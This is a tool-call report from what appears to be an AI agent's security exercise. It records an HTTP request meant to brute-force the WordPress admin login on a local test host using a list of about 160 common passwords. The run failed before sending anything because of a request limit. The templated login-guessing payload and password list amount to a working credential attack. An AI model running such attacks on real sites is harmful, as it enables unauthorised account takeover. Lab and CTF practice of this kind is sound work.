# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mq5zUbhTBTteXmrJwmeJikOX9Y
- **Identifier**: wp_login_brute2

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
exclude-code: 200,404,500
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 150
method: GET
packet: "POST /wp-login.php HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nCookie: wordpress_test_cookie=WP%20Cookie%20check\r\n\r\nlog=admin&pwd={{params(pwd)}}&wp-submit=Log+In&redirect_to=http%3A%2F%2Flocalhost%2Fwp-admin%2F&testcookie=1"
query: {}
redirect-times: 3
runtime_id: d3b52d09-e3d2-4a79-86d2-b79f466c1a0c
timeout: 10
variables:
    pwd:
        - "12345678"
        - "123456789"
        - "1234567890"
        - "12345"
        - "1234567"
        - abc123
        - monkey
        - dragon
        - sunshine
        - princess
        - welcome
        - welcome1
        - master
        - football
        - baseball
        - superman
        - batman
        - trustno1
        - shadow
        - michael
        - jessica
        - hunter
        - ranger
        - buster
        - soccer
        - hockey
        - killer
        - george
        - sexy
        - andrew
        - charlie
        - jordan
        - harley
        - freedom
        - whatever
        - qazwsx
        - michael1
        - chocolate
        - liverpool
        - tequila
        - starwars
        - pass
        - passw0rd
        - p@ssw0rd
        - P@ssw0rd
        - Admin123
        - admin1
        - administrator
        - wpadmin
        - wordpress1
        - rce
        - rce123
        - flag
        - flag123
        - test
        - test123
        - guest
        - user
        - root123
        - toor
        - secret
        - secret123
        - changeme
        - letmein1
        - iloveyou
        - asdfgh
        - zxcvbn
        - qwe123
        - 1q2w3e4r
        - 1qaz2wsx
        - qwerty123
        - abc123456
        - default
        - docker
        - mysql
        - apache
        - wpuser
        - wppassword
        - siteadmin
        - superadmin
        - admin2024
        - admin2026
        - pass123
        - pass1234
        - password1
        - password123
        - abcd1234
        - summer2024
        - winter2024
        - wordpress2024
        - Hello123
        - hello123
        - testpassword
        - testing123
        - dev123
        - dev123456
        - demo
        - demo123
        - example
        - example123
        - sample
        - sample123
        - local
        - local123
        - localhost
        - "123123"
        - "112233"
        - "121212"
        - "666666"
        - "888888"
        - "999999"
        - "12341234"
        - aaaaaa
        - abcabc
        - qweqwe
        - asdasd
        - zxczxc
        - rootroot
        - adminadmin
        - testtest
        - qwertyuiop
        - asdfghjkl
        - 1q2w3e
        - 123qwe
        - a123456
        - 123abc
        - 1a2b3c
        - password2024
        - secret!
        - admin!
        - wp-admin
        - wpsite
        - sandbox
        - hackme
        - ctf
        - ctf123
        - pwn
        - pwned
        - hacker
        - exploit
        - security
        - insecure
        - vulnerable
        - unsafe
        - notsecure
        - n0tsecure
        - s3cret
        - adm1n
        - passwOrd
        - Password1
        - Password12
        - Password1234
        - Summer2024!
        - wp123456
        - wordpress123
        - wordpress1234
``````````

## Execution Result Preview

``````````
OBSERVATIONS:
exec yakc with code failed: Panic Stack:
__yak_main__
483 |     if fuzztag {
 484 |         packets, renderErr = fuzz.RenderHTTPTemplate(packet, variables, maxRequests, requestCtx)
 485 |         if renderErr != nil {
 486 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 487 |         }
 488 |     }
 489 |     for _, renderedPacket := range packets {

YakVM Panic: FuzzTag render failed before sending: template expansion exceeds request limit 150. max-requests=150; no request was sent. Recovery: reduce the FuzzTag combinations or increase max-requests (allowed range 1..500), then retry.[error] exec yakc with code failed: Panic Stack:
__yak_main__
483 |     if fuzztag {
 484 |         packets, renderErr = fuzz.RenderHTTPTemplate(packet, variables, maxRequests, requestCtx)
 485 |         if renderErr != nil {
 486 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 487 |         }
 488 |     }
 489 |     for _, renderedPacket := range packets {

YakVM Panic: FuzzTag render failed before sending: template expansion exceeds request limit 150. max-requests=150; no request was sent. Recovery: reduce the FuzzTag combinations or increase max-requests (allowed range 1..500), then retry.


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/30_do_http_request_wp_login_brute2/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/30_do_http_request_wp_login_brute2/result.txt
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/30_do_http_request_wp_login_brute2/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/30_do_http_request_wp_login_brute2/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/30_do_http_request_wp_login_brute2/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/30_do_http_request_wp_login_brute2/result.txt)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/30_do_http_request_wp_login_brute2/manifest.json)
